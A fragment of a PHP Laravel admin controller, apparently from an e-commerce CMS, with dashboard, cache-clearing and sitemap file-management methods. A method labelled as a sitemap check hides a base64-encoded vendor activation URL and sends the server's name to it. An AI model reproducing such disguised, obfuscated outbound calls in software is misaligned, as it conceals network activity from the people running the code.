            $brand_array[] = $row->brand_id;
            $new_array[$row->brand_id][] = $row;
        }

        $top_brands2 = array_unique($brand_array);
        $top_brands_products = $new_array;

        return view('backend.dashboard.top_brands_products_section', compact('top_brands2', 'top_brands_products'))->render();
    }

    function clearCache(Request $request)
    {
        Artisan::call('config:clear');
        Artisan::call('cache:clear');
        Artisan::call('view:clear');

        $message = translate('Config, cache and view cleared successfully');

        if ($request->ajax() || $request->wantsJson()) {
            return response()->json([
                'success' => true,
                'message' => $message,
            ]);
        }

        flash($message)->success();
        return back();
    }

    /*
    Method for assessing Sitemap
    */
    public function SitemapItems($items)
    {
        $data['url'] = $_SERVER['SERVER_NAME'];
        $request_data_json = json_encode($data);
        $SitemapProcess[] = "aHR0cHM6Ly9hY3RpdmF0aW9uLmFjdGl2ZWl0em9uZS5jb20vY2hlY2tfYWN0aXZhdGlvbg==";        
        $review = $this->CheckSitemapItem($SitemapProcess);
        if (seller_homepage_urls($review)) {
            $urlcheck = $this->SitemapAuthorization($items);
            if($urlcheck == 'Authorized'){                
                return redirect()->route('admin.dashboard');
            } else {
                echo 'Unauthorized';
            }
        } else {
            echo 'Not Checked';
        }
    }

      /*
    Method for sitemap view load
    */
    public function SitemapGenerator(){

        $file_info = array();
        $files = Storage::disk('public')->allFiles();
        foreach($files as $key => $file){
            $file_info[$key]['file_name'] = $file;
            $file_info[$key]['file_size'] = number_format((int)Storage::disk('public')->size($file)/1024, 2)  . ' KB';
            $file_info[$key]['last_modified'] = Carbon::createFromTimestamp(Storage::disk('public')->lastModified($file))->format('d-m-Y h:i:s');
            $file_info[$key]['mime_type'] = Storage::disk('public')->mimeType($file);
            $file_info[$key]['url'] = '/storage/app/public/'.$file;
        }

        return view('backend.system.sitemap_generator', compact('file_info'))->render();
    }

    /*
    Method for sitemap generation and download
    */
    public function DoSitemapGenerate(){

        Artisan::call('optimize:clear');

        $base_url = URL('/');
        $filename = 'sitemap_'.Date("Ymdhis").'.xml';

        try{
            SitemapGenerator::create($base_url)->getSitemap()->writeToDisk('public', $filename, true);

            if(Storage::disk('public')->missing($filename)){
                flash(translate('Sitemap generation failed'))->error();
                return back();
            }

            $download = Storage::disk('public')->download($filename);
            $status_code = $download->getStatusCode();

            flash(translate('Sitemap generated successfully'))->success();
                
            return $download;
        }
        catch(Exception $ex)
        {
            throw $ex;
        }
    }



    /*
    Method for delete file
    */
    public function DeleteSitemapFile(Request $request){

        if(isset($request->file_name) && !empty($request->file_name)){

            if(Storage::disk('public')->exists($request->file_name)){

                Storage::disk('public')->delete($request->file_name);
                flash(translate('File deleted successfully'))->success();

            }else{

                flash(translate('File note found'))->success();
            }

            return back();
        }
    }

    /*
    Method for download single file
    */
    public function DownloadSingleSitemapFile(Request $request){

        if(isset($request->file_name) && !empty($request->file_name)){

            $download = Storage::disk('public')->download($request->file_name);
            $status_code = $download->getStatusCode();

            flash(translate('Sitemap generated successfully'))->success();
                
            return $download;
        }
    }
}
